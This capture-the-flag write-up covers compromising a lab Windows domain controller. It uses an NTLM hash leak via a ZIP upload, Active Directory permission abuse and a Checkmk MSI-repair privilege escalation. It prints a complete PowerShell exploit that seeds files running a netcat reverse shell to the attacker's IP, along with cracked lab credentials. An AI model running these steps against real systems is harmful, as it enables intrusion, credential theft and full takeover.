# NanoCorp Writeup

## Machine Information

| Machine | NanoCorp |
|---|---|
| OS | Windows Server 2022 (Build 20348) |
| Difficulty | Hard |
| Target | 10.129.243.199 (`DC01.nanocorp.htb`) |

> [!Note]
> enjoyeaa

---

## Enumeration

### Nmap

I ran a full TCP scan and found a Windows Server 2022 Domain Controller for `nanocorp.htb` with Apache/PHP on port 80, Kerberos, LDAP, SMB, and **WinRM-SSL only on 5986** (no plain 5985). SMB signing was required and null auth was enabled. unusually but ok.

```
PORT      STATE SERVICE       VERSION
53/tcp    open  domain        Simple DNS Plus
80/tcp    open  http          Apache httpd 2.4.58 (Win64) OpenSSL/3.1.3 PHP/8.2.12
|_http-title: Did not follow redirect to http://nanocorp.htb/
88/tcp    open  kerberos-sec  Microsoft Windows Kerberos
135/tcp   open  msrpc         Microsoft Windows RPC
139/tcp   open  netbios-ssn   Microsoft Windows netbios-ssn
389/tcp   open  ldap          Microsoft Windows Active Directory LDAP (Domain: nanocorp.htb)
445/tcp   open  microsoft-ds?
464/tcp   open  kpasswd5?
593/tcp   open  ncacn_http    Microsoft Windows RPC over HTTP 1.0
636/tcp   open  ldapssl?
3268/tcp  open  ldap
3269/tcp  open  globalcatLDAPssl?
5986/tcp  open  ssl/http      Microsoft HTTPAPI httpd 2.0
9389/tcp  open  mc-nmf        .NET Message Framing
Service Info: Hosts: nanocorp.htb, DC01; OS: Windows; CPE: cpe:/o:microsoft:windows
|_clock-skew: -1m55s
| smb2-security-mode: 3.1.1: Message signing enabled and required
```

I set `domain=nanocorp.htb`, `dc=dc01.nanocorp.htb`, and added both to `/etc/hosts`. Null SMB authenticated but share enumeration and `rpcclient enumdomusers` were denied, and `guest` was disabled, so I moved to the web service.

```bash
nxc smb $ip -u '' -p ''
nxc smb $ip -u '' -p '' --shares
rpcclient -N -U "" $ip   # enumdomusers -> NT_STATUS_ACCESS_DENIED
```

### VHost Discovery > ZIP Resume Upload

`ffuf` with a Host header brute found `hire.nanocorp.htb`. Opening it showed a job application form that accepted **"Upload Your Resume (Zip file only)"**. Zip upload on Windows plus SMB outbound strongly suggested **CVE-2025-24071**, where extracting a `.library-ms` file inside a ZIP makes Windows Explorer reach out to an attacker-controlled SMB path and leak the user's NetNTLMv2 hash.

```bash
ffuf -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-110000.txt \
  -u "http://nanocorp.htb/" -H "Host: FUZZ.nanocorp.htb" -ic -v -fw 22
# [Status: 200] FUZZ: hire
```

![ffuf discovering hire.nanocorp.htb](./images/vhost.png)
![Job application ZIP upload form](./images/website.png)

## Initial Foothold

### CVE-2025-24071 + Responder > `web_svc`

I cloned the public CVE-2025-24071 PoC, generated `payload.library-ms` pointing at my VPN IP `10.10.15.222` packed into `exploit.zip`, started Responder on `tun0`, and submitted the ZIP through the form.

```bash
python3 exploit.py -f payload -i 10.10.15.222
sudo responder -I tun0 -v
# [SMB] NTLMv2-SSP Username : NANOCORP\web_svc
# [SMB] NTLMv2-SSP Hash     : web_svc::NANOCORP:f08e6268fad8b3e2:...
```

![Generating the CVE-2025-24071 exploit ZIP](./images/payload.png)
![Successfully uploaded and extracted ZIP](./images/submit.png)
![Responder capturing NTLMv2 for NANOCORP\web_svc](./images/NTLMv2_hash.png)

Hashcat mode `5600` cracked it to `dksehdgh712!@#`, which validated over SMB as `nanocorp.htb\web_svc` (WinRM-SSL as `web_svc` failed).

```bash
hashcat -m 5600 -a 0 hash.txt /opt/rockyou.txt
# WEB_SVC::NANOCORP:...:dksehdgh712!@#
nxc smb $ip -u web_svc -p $pw
# [+] nanocorp.htb\web_svc:dksehdgh712!@#
```

### ACL Abuse > Kerberos WinRM-SSL as `monitoring_svc`

I checked the Default Domain Policy with `gpp_privileges` and saw that **`web_svc` had both `SeBatchLogonRight` and `SeInteractiveLogonRight`**. `bloodyad get writable` showed `web_svc` had WRITE over its own AD object, and BloodHound showed an `AddSelf` edge from `web_svc` to `IT_Support`.

```bash
nxc smb $ip -u $user -p $pw -M gpp_privileges
bloodyad --host $ip -u $user -p $pw get writable
bloodyad --host $ip -u $user -p $pw add groupMember 'IT_Support' 'web_svc'
```

![GPO user rights including web_svc interactive and batch logon](./images/gpp_priv.png)
![AddSelf edge web_svc > IT_Support](./images/addself.png)
![web_svc added to IT_Support](./images/join_IT.png)

`IT_Support` had `ForceChangePassword` over `monitoring_svc`, so I reset that password to `Password123!`. Direct NTLM/LDAP logon as `monitoring_svc` still failed because that account was in **`Protected Users`** (which restricts NTLM/RC4), so I requested a Kerberos TGT with `getTGT.py` and authenticated with the ccache over LDAP and then WinRM-SSL.

```bash
bloodyad --host $ip -u $user -p $pw set password 'monitoring_svc' 'Password123!'
getTGT.py $domain/monitoring_svc:'Password123!' -dc-ip $ip -k
KRB5CCNAME=monitoring_svc.ccache nxc ldap $dc -d $domain --use-kcache
```

![ForceChangePassword IT_Support > monitoring_svc](./images/force_change_pw.png)
![monitoring_svc in Protected Users and Remote Management Users](./images/protected_user.png)
![Kerberos LDAP auth with monitoring_svc.ccache](./images/use_kcache.png)

Nmap had shown only port `5986` (TLS), so plain `evil-winrm-py` on 5985 failed. I generated a proper `krb5.conf` with `nxc --generate-krb5-file`, added `dns_canonicalize_host = false` and `rdns = false`, and connected with `-k --ssl --port 5986` to read `user.txt`.

```bash
KRB5CCNAME=monitoring_svc.ccache nxc smb $dc -d $domain --generate-krb5-file nanocorp.krb5
export KRB5_CONFIG="$PWD/nanocorp.krb5"
KRB5CCNAME=monitoring_svc.ccache evil-winrm-py -i $dc -k --ssl --port 5986
type C:\Users\monitoring_svc\Desktop\user.txt
# 975301d8a18e4cfb449e568743168784
```

![krb5.conf tweaks and user flag over WinRM-SSL](./images/user.png)

---

## Privilege Escalation

### Checkmk 2.1 and the Cached MSI Path

As `monitoring_svc` I enumerated `C:\Program Files (x86)`, where `checkmk\service` was access-denied, and `C:\ProgramData\checkmk\agent`, which was readable by `BUILTIN\Users`. The file `cmk_agent_uninstall.txt` reported **"Checkmk monitoring agent service - 2.1, 64-bit"**, and the `CheckmkService` registry key showed `ObjectName: LocalSystem` with `ImagePath` under `Program Files (x86)\checkmk\service\check_mk_agent.exe`.

```powershell
type C:\ProgramData\checkmk\agent\cmk_agent_uninstall.txt
Get-ItemProperty -Path "HKLM:\SYSTEM\CurrentControlSet\Services\CheckMk*"
icacls .
```

![CheckmkService running as LocalSystem](./images/HKLM.png)
![Checkmk 2.1 version string](./images/checkmk_agent.png)

Checkmk 2.1 is affected by **CVE-2024-0670**, a privilege escalation in the MSI repair Custom Action. To trigger a repair I needed the cached `.msi` path, which Windows Installer stores in `InstallProperties` under the SYSTEM SID `S-1-5-18`.

```powershell
(Get-ItemProperty 'HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\Installer\UserData\S-1-5-18\Products\*\InstallProperties' |
 Where-Object { $_.DisplayName -like '*Check MK*' } | Select-Object -First 1).LocalPackage
# C:\Windows\Installer\1e6f2.msi
```

![LocalPackage resolving to C:\Windows\Installer\1e6f2.msi](./images/msi_check.png)

### Why `web_svc` and `C:\Windows\Temp`

The public PoC `checkmk.ps1` starts by testing read/write access to `C:\Windows\Temp`, then seeds thousands of `cmk_all_<PID>_<ctr>.cmd` files and runs `msiexec.exe /fa "<Installer>"`. Its default `-Cmd` is only `whoami > C:\Windows\Temp\whoami.txt` as a proof of execution.

From my `monitoring_svc` session, `C:\Windows\Temp` was blocked by ACL. Using RunasCs as `web_svc` (`-l 2 -p`), I checked `icacls C:\windows\temp` and confirmed the reason why that account could stage files there.

```
C:\windows\temp BUILTIN\Users:(CI)(S,WD,AD,X)
                BUILTIN\Administrators:(F)
                NT AUTHORITY\SYSTEM:(F)
                NANOCORP\web_svc:(OI)(CI)(F)
```

`web_svc` had explicit **FullControl** on `C:\Windows\Temp`, and the GPO had granted it Interactive logon so `RunasCs -l 2` worked. I uploaded `RunasCs.exe`, `nc.exe`, and my modified `shell.ps1` PoC into `C:\programdata\` from the `monitoring_svc` WinRM session.

```bash
param(
    [int]$MinPID = 1000,
    [int]$MaxPID = 15000,
    [string]$LHOST = "10.10.15.222",
    [string]$LPORT = "4444"
)

$NcPath = "C:\programdata\nc.exe"
$BatchPayload = "@echo off`r`n$NcPath -e cmd.exe $LHOST $LPORT"

$msi = (Get-ItemProperty 'HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\Installer\UserData\S-1-5-18\Products\*\InstallProperties' |
        Where-Object { $_.DisplayName -like '*mk*' } |
        Select-Object -First 1).LocalPackage

if (!$msi) {
    Write-Error "Could not find Checkmk MSI"
    return
}

Write-Host "[*] Found MSI at $msi"
Write-Host "[*] Seeding files..."

foreach ($ctr in 0..1) {
    for ($num = $MinPID; $num -le $MaxPID; $num++) {
        $filePath = "C:\Windows\Temp\cmk_all_$($num)_$($ctr).cmd"
        try {
            [System.IO.File]::WriteAllText($filePath, $BatchPayload, [System.Text.Encoding]::ASCII)
            Set-ItemProperty -Path $filePath -Name IsReadOnly -Value $true -ErrorAction SilentlyContinue
        } catch {}
    }
}

Write-Host "[*] Seeding complete. Triggering MSI repair..."
Start-Process "msiexec.exe" -ArgumentList "/fa `"$msi`" /qn /l*vx C:\Windows\Temp\cmk_repair.log" -Wait
Write-Host "[*] Done! Check listener."
```

### The MSI Repair Abuse

**I never modify `C:\Windows\Installer\1e6f2.msi` itself.** The `.msi` stays intact. The vulnerability is in Checkmk's **Custom Action** that runs during `msiexec /fa` with `SYSTEM` privileges it iterates over PIDs and executes `C:\Windows\Temp\cmk_all_<PID>_<ctr>.cmd` to stop the running agent before reinstalling. Because `C:\Windows\Temp` is writable by `web_svc`, I pre-seed every likely filename with my payload, set them read-only, and then let MSI repair pick one and execute it as `SYSTEM`.

I first tried to execute `shell.ps1` via `RunasCs` and hit `Access to the path 'C:\programdata\shell.ps1' is denied` because the uploaded script was not readable by `web_svc`. Granting `web_svc:(RX)` on `shell.ps1` (and `Everyone:(RX)` on `nc.exe`) fixed it, and the run succeeded.

```powershell
icacls C:\programdata\shell.ps1 /grant "web_svc:(RX)"
.\RunasCs.exe web_svc 'dksehdgh712!@#' 'powershell.exe -ExecutionPolicy Bypass -File C:\programdata\shell.ps1' -l 2 -p -t 300000
# [*] Found MSI at C:\Windows\Installer\1e6f2.msi
# [*] Seeding files...
# [*] Seeding complete. Triggering MSI repair...
# [*] Done! Check listener.
```

## Root

My `nc -nvlp 4444` listener caught the SYSTEM reverse shell, and I read `root.txt`.

```
Connection received on 10.129.243.199 54748
C:\Windows\system32> whoami
nt authority\system
C:\Windows\system32> type C:\Users\Administrator\Desktop\root.txt
870ab6015c12a68b764c47bc3d8ac6da
```

![RunasCs execution, icacls fix, and SYSTEM root shell](./images/root.png)

---

## Lessons Learned

- **CVE-2025-24071 turns a ZIP upload into an NTLM leak.** A `.library-ms` inside an extracted ZIP makes Explorer authenticate to an attacker SMB server; Responder plus hashcat gave `web_svc` with no web exploit needed.
- **Protected Users forces Kerberos.** `monitoring_svc`'s password reset was correct but NTLM/LDAP failed until I used `getTGT.py -k` and a ccache; WinRM-SSL was on 5986 only, and `dns_canonicalize_host = false` / `rdns = false` in `krb5.conf` avoided name-resolution issues.
- **`Uninstall` vs `Installer\UserData\S-1-5-18\Products\*\InstallProperties`.** The former tells you what is installed and its version; the latter gives `LocalPackage`, the cached MSI path needed for `msiexec /fa`.
- **MSI repair is a SYSTEM execution primitive.** I did not patch the `.msi`; I abused a SYSTEM Custom Action that reads user-writable `C:\Windows\Temp`, seeding every candidate `cmk_all_<PID>_<ctr>.cmd` because the PID chosen by the Custom Action is unknown.
- **ACLs decide which identity can stage the payload.** `NANOCORP\web_svc:(OI)(CI)(F)` on `C:\Windows\Temp` made `web_svc` the staging user; files uploaded by `monitoring_svc` needed `icacls ... /grant "web_svc:(RX)"` before PowerShell could even read them.
- **RunasCs argument structure matters.** The whole command line must be one quoted positional argument, and `^` is a `cmd.exe` escape, not PowerShell's; passing stray tokens makes `CreateProcessWithLogonW` fail with file-not-found.

---

## Tools & References

| Tool | Purpose |
|---|---|
| nmap | Full TCP port scan, service and clock skew discovery |
| ffuf | VHost fuzzing (`hire.nanocorp.htb`) |
| CVE-2025-24071 PoC | `.library-ms` ZIP generation for NTLM coercion |
| Responder | SMB listener capturing `web_svc` NetNTLMv2 |
| hashcat | NetNTLMv2 cracking (mode 5600) |
| nxc | SMB/LDAP/WinRM auth checks, GPO privilege extraction, krb5.conf generation |
| bloodyad | AD ACL abuse (AddSelf into `IT_Support`, ForceChangePassword on `monitoring_svc`) |
| getTGT.py | Kerberos TGT acquisition for Protected Users account |
| evil-winrm-py | Kerberos WinRM-SSL shell |
| RunasCs | Interactive logon as `web_svc` to stage files in `C:\Windows\Temp` |
| icacls | Granting read/execute on uploaded script and nc binary |
| PowerShell (`msiexec /fa`) | Cached MSI repair triggering SYSTEM Custom Action |
| nc | Reverse shell listener |

**References:**
- [CVE-2025-24071 PoC (ThemeHackers)](https://github.com/ThemeHackers/CVE-2025-24071)
- [Checkmk CVE-2024-0670 advisory](https://checkmk.com/werks?version=2.3.0&edition=raw&search=0670)
- [RunasCs (Antonio Coco)](https://github.com/antonioCoco/RunasCs)
- [Windows Installer (`msiexec`) documentation (Microsoft Learn)](https://learn.microsoft.com/en-us/windows/win32/msi/windows-installer-portal)
- [Protected Users Security Group (Microsoft Learn)](https://learn.microsoft.com/en-us/windows-server/security/credentials-protection-and-management/protected-users-security-group)
